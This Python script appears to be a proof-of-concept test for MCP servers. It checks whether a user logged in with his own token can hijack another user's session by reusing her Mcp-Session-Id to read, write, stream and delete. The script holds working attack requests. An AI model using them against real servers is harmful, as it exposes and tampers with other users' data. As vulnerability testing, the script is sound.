#!/usr/bin/env python3
"""Chico do Pentest, logged in with his OWN valid token, uses Papa-Figo's MCP session id.

Controls (must hold, else the run is invalid):
  C1  no token -> 401 (authentication is enforced)
  C2  Papa-Figo creates a session, stores a note, reads it back
  C3  Chico in his own session sees no notes
Attacks, with Chico's token and Papa-Figo's Mcp-Session-Id:
  A1  read_notes  -> Papa-Figo's note
  A2  add_note    -> lands in Papa-Figo's session
  A3  GET         -> opens the session's notification stream
  A4  DELETE      -> ends Papa-Figo's session
Exit 0: at least one attack worked. Exit 1: every attack refused. Exit 2: a control failed.
Python standard library only.
"""
import http.client
import json
import os
import sys
import urllib.error
import urllib.request

HOST, PORT = "127.0.0.1", int(sys.argv[1]) if len(sys.argv) > 1 else 8080
URL = f"http://{HOST}:{PORT}/mcp"
TOKEN = {"papafigo": "token-papafigo", "chico": "token-chico"}
SECRET = "Papa-Figo: card ending 4421, appointment on Nov 15"
PV = "2025-06-18"

COLOR = (sys.stdout.isatty() or os.environ.get("FORCE_COLOR")) and not os.environ.get("NO_COLOR")
WHO = {"papafigo": "35", "chico": "36", "leak": "97;41", "ok": "32"}


def paint(kind, s):
    return f"\033[{WHO[kind]}m{s}\033[0m" if COLOR else s


def say(who, msg):
    print(f"{paint(who, f'[{who:8}]') if who in WHO else f'[{who:8}]'} {msg}", flush=True)


def headers(user, sid):
    h = {"Content-Type": "application/json", "Accept": "application/json, text/event-stream"}
    if user:
        h["Authorization"] = f"Bearer {TOKEN[user]}"
    if sid:
        h["Mcp-Session-Id"] = sid
        h["MCP-Protocol-Version"] = PV
    return h


def post(body, user=None, sid=None):
    req = urllib.request.Request(URL, data=json.dumps(body).encode(), headers=headers(user, sid))
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            raw, new_sid, status = r.read().decode(), r.headers.get("Mcp-Session-Id"), r.status
    except urllib.error.HTTPError as e:
        return e.code, None, []
    msgs = [json.loads(l[5:]) for l in raw.splitlines() if l.startswith("data:")]
    if not msgs and raw.strip().startswith("{"):
        msgs = [json.loads(raw)]
    return status, new_sid, msgs


def init(user):
    status, sid, _ = post({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {
        "protocolVersion": PV, "capabilities": {}, "clientInfo": {"name": f"{user}-client", "version": "1"}}}, user)
    post({"jsonrpc": "2.0", "method": "notifications/initialized"}, user, sid)
    return sid


def call(user, sid, tool, args=None, rid=2):
    status, _, msgs = post({"jsonrpc": "2.0", "id": rid, "method": "tools/call",
                            "params": {"name": tool, "arguments": args or {}}}, user, sid)
    res = next((m for m in msgs if m.get("id") == rid), {})
    text = " ".join(c.get("text", "") for c in res.get("result", {}).get("content", []))
    return status, text


def raw(method, user, sid):
    """GET / DELETE on the MCP endpoint; returns (status, content type). A GET stream stays open, so only the
    status line and headers are read."""
    c = http.client.HTTPConnection(HOST, PORT, timeout=5)
    h = headers(user, sid)
    h["Accept"] = "text/event-stream"
    c.request(method, "/mcp", headers=h)
    r = c.getresponse()
    out = r.status, r.getheader("Content-Type") or ""
    c.close()
    return out


def main():
    status, _, _ = post({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}})
    c1 = status == 401
    say("control", f"C1 no token -> HTTP {status}")

    papa = init("papafigo")
    call("papafigo", papa, "add_note", {"text": SECRET}, 3)
    _, own = call("papafigo", papa, "read_notes", rid=4)
    c2 = SECRET in own
    say("papafigo", f"C2 session {papa[:8]}... stores and reads back: {own}")

    chico = init("chico")
    _, chico_own = call("chico", chico, "read_notes", rid=5)
    c3 = SECRET not in chico_own
    say("chico", f"C3 own session {chico[:8]}... -> {chico_own}")

    if not (c1 and c2 and c3):
        say("control", f"INVALID: a control failed (C1={c1} C2={c2} C3={c3})")
        return 2

    print()
    say("chico", f"now using his own token with Papa-Figo's session id {papa[:8]}...")
    s1, t1 = call("chico", papa, "read_notes", rid=6)
    a1 = SECRET in t1
    say("leak" if a1 else "ok", f"A1 read_notes -> HTTP {s1} {t1 or '(refused)'}")

    s2, _ = call("chico", papa, "add_note", {"text": "written by Chico"}, 7)
    _, after = call("papafigo", papa, "read_notes", rid=8)
    a2 = "written by Chico" in after
    say("leak" if a2 else "ok", f"A2 add_note -> HTTP {s2}; Papa-Figo now reads {after}")

    s3, ctype = raw("GET", "chico", papa)
    a3 = s3 == 200 and "event-stream" in ctype
    say("leak" if a3 else "ok", f"A3 GET notification stream -> HTTP {s3} {ctype}")

    s4, _ = raw("DELETE", "chico", papa)
    s5, alive = call("papafigo", papa, "read_notes", rid=9)
    a4 = s4 in (200, 202, 204) and SECRET not in alive
    say("leak" if a4 else "ok", f"A4 DELETE -> HTTP {s4}; Papa-Figo's next call -> HTTP {s5}")

    print()
    worked = [n for n, ok in (("A1", a1), ("A2", a2), ("A3", a3), ("A4", a4)) if ok]
    if worked:
        say("leak", f"VULNERABLE (this app): authenticated as Chico, {len(worked)}/4 attacks on Papa-Figo's session worked "
                    f"({', '.join(worked)})")
        return 0
    say("ok", "NOT VULNERABLE (this app): every request with another user's session id was refused")
    return 1


if __name__ == "__main__":
    sys.exit(main())
